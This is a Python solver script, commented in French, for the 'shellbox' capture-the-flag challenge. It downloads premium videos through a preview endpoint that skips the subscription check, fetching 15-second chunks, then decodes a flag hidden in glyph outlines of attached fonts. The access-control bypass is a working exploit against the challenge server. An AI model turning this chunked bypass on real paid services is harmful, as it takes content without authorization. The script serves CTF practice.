#!/usr/bin/env python3
"""
shellbox (BSides Algiers 2k26, misc, id 122) — solveur

Principe :
  1. Le catalogue /api/videos expose les vidéos premium et leur duree.
  2. /video/<id>/stream renvoie 403 pour les videos premium, MAIS
     /video/seek-preview/<id> ne verifie pas l'abonnement : il suffit de
     demander des fenetres de 15 s (limite imposee par le serveur) pour
     recuperer l'integralite de chaque video premium.
  3. Une des videos premium ("The Secret Signal") transporte des pistes
     invisibles dans le player : un sous-titre ASS ("Signal transcript",
     texte "X" dans une police volontairement vide) et des polices TTF
     attachees (ShellboxBlank.ttf + ShellboxSignal1..4.ttf, une par chunk).
  4. Le glyphe "X" de chaque police ShellboxSignal dessine en realite une
     partie du flag, avec les contours exacts de DejaVu Sans. On decode
     chaque glyphe en comparant ses contours a ceux de DejaVuSans.ttf, puis
     on concatene les morceaux dans l'ordre des chunks.

Dependances : requests, fontTools, Pillow, ffmpeg/ffprobe, DejaVuSans.ttf.
Usage : python3 solve.py
"""

import json
import os
import re
import string
import subprocess
import sys
import tempfile
import urllib3
import requests

from fontTools.ttLib import TTFont

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = os.environ.get("SHELLBOX_URL", "https://misc-shellbox.challenges.bsides.shellmates.club")
CHUNK_SECONDS = 15  # limite serveur : "Preview interval must not exceed 15 seconds"
TIMEOUT = 30


def fetch_catalog(session):
    r = session.get(f"{BASE}/api/videos", headers={"Accept": "application/json"}, timeout=TIMEOUT)
    r.raise_for_status()
    return r.json()


def download_premium_chunks(session, video, outdir):
    """Recupere une video premium morceau par morceau via seek-preview."""
    vid = video["id"]
    duration = int(video.get("duration_seconds") or video.get("duration") or 0)
    chunks = []
    for start in range(0, duration, CHUNK_SECONDS):
        end = min(start + CHUNK_SECONDS, duration)
        r = session.get(
            f"{BASE}/video/seek-preview/{vid}",
            headers={"X-Seek-Start": str(start), "X-Seek-End": str(end)},
            timeout=TIMEOUT,
        )
        if r.status_code != 200:
            raise RuntimeError(f"seek-preview {vid} [{start},{end}] -> HTTP {r.status_code}: {r.text[:200]}")
        path = os.path.join(outdir, f"{vid}_seg_{start:03d}_{end:03d}.webm")
        with open(path, "wb") as f:
            f.write(r.content)
        chunks.append({"start": start, "end": end, "path": path, "size": len(r.content)})
    return chunks


def ffprobe_streams(path):
    out = subprocess.check_output(
        [
            "ffprobe", "-v", "error", "-show_entries",
            "stream=index,codec_type,codec_name:stream_tags=filename,title",
            "-of", "json", path,
        ],
        text=True,
    )
    return json.loads(out).get("streams", [])


def extract_tracks(path, workdir, tag):
    """Extrait le sous-titre et les pieces jointes (polices) d'un WebM."""
    streams = ffprobe_streams(path)
    subtitles = [s for s in streams if s.get("codec_type") == "subtitle"]
    attachments = [s for s in streams if s.get("codec_type") == "attachment"]
    result = {"subtitles": [], "attachments": []}

    if subtitles:
        ass_path = os.path.join(workdir, f"{tag}.ass")
        subprocess.run(
            ["ffmpeg", "-y", "-loglevel", "error", "-i", path, "-map", "0:s:0", "-c:s", "copy", ass_path],
            check=True,
        )
        result["subtitles"].append(ass_path)

    # ffmpeg attend un nom de fichier de sortie pour -dump_attachment:t:N
    for idx, stream in enumerate(attachments):
        filename = (stream.get("tags") or {}).get("filename") or f"attachment_{idx}.bin"
        out_path = os.path.join(workdir, f"{tag}_t{idx}_{os.path.basename(filename)}")
        subprocess.run(
            [
                "ffmpeg", "-y", "-loglevel", "error",
                "-dump_attachment:t:%d" % idx, out_path,
                "-i", path, "-f", "null", "-",
            ],
            check=True,
        )
        result["attachments"].append({"filename": filename, "path": out_path})
    return result


# ---------------------------------------------------------------------------
# Decodage des polices "signal"
# ---------------------------------------------------------------------------

def find_dejavu_sans():
    candidates = [
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        "/usr/share/fonts/dejavu/DejaVuSans.ttf",
    ]
    for p in candidates:
        if os.path.isfile(p):
            return p
    try:
        p = subprocess.check_output(["fc-match", "-f", "%{file}", "DejaVu Sans"], text=True).strip()
        if p and os.path.isfile(p):
            return p
    except Exception:
        pass
    raise FileNotFoundError("DejaVuSans.ttf introuvable (necessaire pour identifier les glyphes)")


def contours_of(font, glyph_name, min_points=2):
    """Retourne les contours d'un glyphe simple sous forme de listes de points."""
    g = font["glyf"][glyph_name]
    if g.numberOfContours <= 0:
        return []
    coords = list(g.coordinates)
    contours, start = [], 0
    for end in g.endPtsOfContours:
        pts = [(int(x), int(y)) for x, y in coords[start:end + 1]]
        if len(pts) >= min_points:  # DejaVu contient parfois des contours a 1 point
            contours.append(pts)
        start = end + 1
    return contours


def contour_group_key(contours, x_min):
    """Signature invariant par translation horizontale / ordre des contours."""
    return tuple(sorted(
        (frozenset((x - x_min, y) for x, y in c) for c in contours),
        key=lambda s: (min(p[0] for p in s), min(p[1] for p in s)),
    ))


def build_reference_db(dejavu_path):
    ref = TTFont(dejavu_path)
    cmap = ref.getBestCmap()
    chars = string.ascii_letters + string.digits + "{}_?!@#$%^&*()-+=[]:;,.~"
    db = {}
    for ch in chars:
        gname = cmap.get(ord(ch))
        if not gname or gname not in ref["glyf"]:
            continue
        cs = contours_of(ref, gname)
        if not cs:
            continue
        xmin = min(x for c in cs for x, y in c)
        db.setdefault(contour_group_key(cs, xmin), []).append(ch)
    return db


def split_glyph_into_chars(contours):
    """Regroupe les contours par personnage (les contours d'un meme glyphe se chevauchent en x)."""
    boxes = [(min(x for x, y in c), max(x for x, y in c)) for c in contours]
    order = sorted(range(len(contours)), key=lambda i: boxes[i][0])
    groups, cur, cur_max = [], [], None
    for i in order:
        xmin, xmax = boxes[i]
        if cur and xmin > cur_max:
            groups.append(cur)
            cur, cur_max = [], None
        cur.append(contours[i])
        cur_max = xmax if cur_max is None else max(cur_max, xmax)
    if cur:
        groups.append(cur)
    return groups


def decode_signal_font(ttf_path, ref_db):
    """Decode la chaine dessinee dans le glyphe 'X' d'une police ShellboxSignal."""
    ft = TTFont(ttf_path)
    if "X" not in ft.getGlyphOrder():
        return ""
    contours = contours_of(ft, "X")
    if not contours:
        return ""  # police "blank" : glyphe X vide

    out = ""
    for grp in split_glyph_into_chars(contours):
        xmin = min(x for c in grp for x, y in c)
        candidates = ref_db.get(contour_group_key(grp, xmin))
        if not candidates:
            raise ValueError(f"Glyphe inconnu dans {ttf_path} (xmin={xmin})")
        out += candidates[0]
    return out


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "shellbox-solver/1.0"

    workdir = tempfile.mkdtemp(prefix="shellbox_", dir="/tmp/opencode")
    print(f"[*] Dossier de travail : {workdir}")

    catalog = fetch_catalog(session)
    premium = [v for v in catalog if v.get("premium")]
    print(f"[*] {len(premium)} videos premium dans le catalogue")

    ref_db = build_reference_db(find_dejavu_sans())
    flag_parts = []

    for video in premium:
        print(f"[*] {video['title']} ({video['id']}, {video['duration_seconds']} s)")
        vdir = os.path.join(workdir, video["id"])
        os.makedirs(vdir, exist_ok=True)
        chunks = download_premium_chunks(session, video, vdir)
        print(f"    {len(chunks)} morceaux telecharges via /video/seek-preview")

        # On traite les morceaux dans l'ordre chronologique.
        chunks.sort(key=lambda c: c["start"])
        for c in chunks:
            tag = f"seg_{c['start']:03d}_{c['end']:03d}"
            tracks = extract_tracks(c["path"], vdir, tag)
            if tracks["subtitles"]:
                print(f"    [+] {tag}: sous-titre extrait -> {os.path.basename(tracks['subtitles'][0])}")
            for att in tracks["attachments"]:
                text = ""
                try:
                    text = decode_signal_font(att["path"], ref_db)
                except Exception as exc:  # police non-TTF ou glyphe absent
                    print(f"    [!] {att['filename']}: {exc}")
                if text:
                    print(f"    [+] {tag}: {att['filename']} -> {text!r}")
                    flag_parts.append(text)
                else:
                    print(f"    [.] {tag}: {att['filename']} (glyphe X vide)")

    full_text = "".join(flag_parts)
    print(f"\n[*] Texte reconstruit : {full_text}")
    m = re.search(r"shellmates\{[^}]+\}", full_text)
    if not m:
        print("[-] Aucun flag au format shellmates{...} trouve")
        sys.exit(1)
    flag = m.group(0)
    print(f"[+] FLAG : {flag}")

    # Trace de verification : on sauvegarde le texte reconstruit et les morceaux.
    with open(os.path.join(workdir, "recovered_flag.txt"), "w") as f:
        f.write(flag + "\n")
    print(f"[*] Artefacts conserves dans {workdir}")


if __name__ == "__main__":
    main()
